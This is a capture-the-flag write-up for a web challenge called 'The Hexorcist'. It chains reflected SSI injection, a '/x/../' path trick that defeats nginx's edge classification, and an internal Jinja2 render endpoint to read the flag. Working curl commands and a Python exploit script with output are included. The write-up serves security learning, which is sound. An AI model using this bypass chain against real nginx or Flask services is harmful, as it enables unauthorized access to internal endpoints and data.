# The Hexorcist (MCTF)

- **Category:** Web
- **Target:** `http://10.240.5.35:1024`
- **Flag:** `MCTF26{1_l0v3_ch41n1ng_551_4nd_55T1}`

The chain went through reflected SSI in a search page, a path trick that confused nginx's edge classification, and an internal Jinja2 render endpoint that handed over the flag once I had a ticket. Here's how I put it together.

## What the config told me

From `nginx/default.conf`:

- `map $request_uri $edge_tag { default ""; ~^/portal/ "external"; }`
- `ssi on` on `/` and `/portal/`
- `/internal/` and `/fragments/` are `internal;`
- `proxy_set_header X-Edge $edge_tag;`

And in `backend/app.py`:

- `/portal/search?q=...` reflects `q` raw into HTML (filters: len>420, NUL, CR, LF)
- `/internal/ticket` and `/internal/render` call `guarded_internal()` which blocks when `X-Edge == external`
- `/internal/render?tpl=...` renders with `SandboxedEnvironment(undefined=StrictUndefined, autoescape=True).from_string(tpl).render(docs=desk)`
- `DocumentDesk.read(ticket, "ops/console")` returns `FLAG` for a valid ticket

The interesting mismatch: SSI was on for `/` and `/portal/`, while `/internal/*` was marked `internal` and guarded by Flask's `X-Edge == "external"` check. The edge guard keyed off the raw `$request_uri` prefix, but routing used the normalized URI. That was the crack.

## Making the search page echo SSI

The search page reflects `q` into the HTML with no SSI/HTML sanitization — only length and CR/LF/NUL checks. I asked for `/x/../portal/search?...` with `--path-as-is`: nginx normalized the route to `/portal/search` (SSI on, reflected input) but kept `$request_uri` starting with `/x/`, so the `map $request_uri $edge_tag` produced an empty edge tag. That let the SSI subrequests into `/internal/*`, past both the nginx `internal` exposure and the Flask edge guard.

First I confirmed SSI injection by including the footer fragment:

```bash
curl -sS --path-as-is \
  "http://10.240.5.35:1024/x/../portal/search?q=%3C!--%23include%20virtual%3D%22%2Ffragments%2Ffooter%22%20--%3E" \
  | grep -B1 -A2 'No matches for:'
```

The injected include executed and rendered the footer fragment. Good, the primitive worked.

## Grabbing an internal ticket

Same trick, but include `/internal/ticket`:

```bash
curl -sS --path-as-is \
  "http://10.240.5.35:1024/x/../portal/search?q=%3C!--%23include%20virtual%3D%22%2Finternal%2Fticket%22%20--%3E" \
  | grep -oP 'No matches for: \K.*?(?=</p>)'
```

That gave me a ticket, for example `91359d6892b5a648da9a8664`.

## Rendering the flag

The internal render endpoint evaluates Jinja2 in a sandbox with `docs=DocumentDesk()`, so a valid ticket via `docs.read(ticket, "ops/console")` returns the flag. I built the SSI payload around that:

```python
import http.client, urllib.parse, re

ticket = '91359d6892b5a648da9a8664'
tpl = "{{docs.read('" + ticket + "','ops/console')}}"
ssi = f'<!--#include virtual="/internal/render?tpl={urllib.parse.quote(tpl, safe="")}" -->'
q = urllib.parse.quote(ssi, safe='')

conn = http.client.HTTPConnection('10.240.5.35', 1024, timeout=10)
conn.request('GET', f'/x/../portal/search?q={q}')
body = conn.getresponse().read().decode('utf-8', errors='replace')
conn.close()

m = re.search(r'No matches for: (.*?)</p>', body, re.DOTALL)
print(m.group(1) if m else body[:500])
```

```text
MCTF26{1_l0v3_ch41n1ng_551_4nd_55T1}
```

## What I took from it

- Reflected `q` on the search page was unsanitized for SSI, which gave me the injection point.
- Trusting the `$request_uri` prefix for the `X-Edge` classification while routing on the normalized URI is what turned a normalized path into an auth bypass.
- Once the edge guard was gone, the internal render endpoint plus a valid ticket was enough to read the flag.
